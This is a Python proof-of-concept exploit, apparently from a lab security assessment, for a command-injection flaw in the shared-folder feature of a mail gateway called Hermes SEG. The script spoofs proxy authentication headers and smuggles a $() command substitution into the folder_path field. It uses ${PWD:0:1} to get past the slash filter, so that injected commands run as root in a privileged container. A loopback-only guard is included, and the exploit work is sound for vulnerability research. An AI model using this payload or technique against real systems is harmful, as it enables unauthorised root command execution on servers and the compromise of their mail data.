#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
F-004 — Mailbox user -> command execution via the shared-folder ACL script
=========================================================================

Hermes SEG 261102, CWE-78. LAB ONLY.

`share_folder` takes `form.folder_path`, only trims it, and passes it to
`sync_user_folder_acl_file.cfm`, which builds a `#!/bin/bash` script containing
`docker exec -i hermes_dovecot sh -c "mkdir -p '<path>' ..."`. Quotes and `$()`
survive the single `'/' -> '.'` replacement, and the script is chmod'ed and
executed inside the privileged `hermes_commandbox` container.

The lab has no nginx/Authelia, so this script sends the `Remote-*` headers that
nginx injects after Authelia; in a real deployment an authenticated mailbox
session supplies the same values.

Usage:
  python3 f004_shared_folder_rce.py --user alice@lab.local --share-with bob@lab.local
"""

import argparse
import os
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LOOPBACK = {"127.0.0.1", "localhost", "::1"}
DEFAULT_BASE = "http://127.0.0.1:8888"
DEFAULT_MARKER_DIR = "/tmp/opencode/hermes-lab/config/hermes/opt/hermes/tmp"


def guard(base, force):
    host = urllib.parse.urlparse(base).hostname
    if host not in LOOPBACK and not force:
        sys.exit("refusing non-loopback target %r (use --force-lab for an isolated lab)" % host)
    return base.rstrip("/")


def http_post(url, headers, form, timeout=40):
    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **kw):
            return None

    data = urllib.parse.urlencode(form).encode()
    hdrs = {"User-Agent": "hermes-lab-poc-f004/1.0"}
    hdrs.update(headers)
    req = urllib.request.Request(url, data=data, headers=hdrs, method="POST")
    opener = urllib.request.build_opener(NoRedirect)
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "ERROR: %s" % e


def main():
    p = argparse.ArgumentParser(description="F-004 lab PoC (isolated lab only)")
    p.add_argument("--base", default=DEFAULT_BASE)
    p.add_argument("--user", default="alice@lab.local")
    p.add_argument("--share-with", default="bob@lab.local", help="second active mailbox in the domain")
    p.add_argument("--marker-dir", default=DEFAULT_MARKER_DIR)
    p.add_argument("--payload", default="", help="override; must not contain a literal slash")
    p.add_argument("--wait", type=int, default=25)
    p.add_argument("--timeout", type=int, default=40)
    p.add_argument("--force-lab", action="store_true")
    args = p.parse_args()
    base = guard(args.base, args.force_lab)

    stamp = str(int(time.time()))
    # No literal '/' because the application replaces it with '.'; ${PWD:0:1} is '/'.
    payload = args.payload or (
        "$(id>${PWD:0:1}opt${PWD:0:1}hermes${PWD:0:1}tmp${PWD:0:1}f004_%s)" % stamp
    )
    marker = os.path.join(args.marker_dir, "f004_%s" % stamp if not args.payload else "f004_poc")
    try:
        os.unlink(marker)
    except OSError:
        pass

    headers = {
        "Remote-User": args.user,
        "Remote-Email": args.user,
        "Remote-Name": "Lab User",
        "Remote-Groups": "mailboxes",
        "Cookie": "lab=1",
    }
    url = "%s/users/2/view_shared_folders.cfm" % base
    print("[*] POST %s (folder_path=%r)" % (url, payload))
    status, body = http_post(
        url,
        headers,
        {
            "action": "share_folder",
            "folder_path": payload,
            "shared_with_username": args.share_with,
            "can_read": "1",
        },
        args.timeout,
    )
    print("[*] HTTP %s" % status)

    deadline = time.time() + args.wait
    while time.time() < deadline and not os.path.exists(marker):
        time.sleep(1)

    if not os.path.exists(marker):
        print("[-] FAIL: marker %s not found" % marker)
        print("    require sharing.enabled=yes and a second active mailbox in the same domain")
        return 1

    with open(marker) as fh:
        output = fh.read().strip()
    print("[+] marker %s: %s" % (marker, output[:120]))
    print("[+] PASS: the generated ACL script executed the injected command as root")
    return 0


if __name__ == "__main__":
    sys.exit(main())
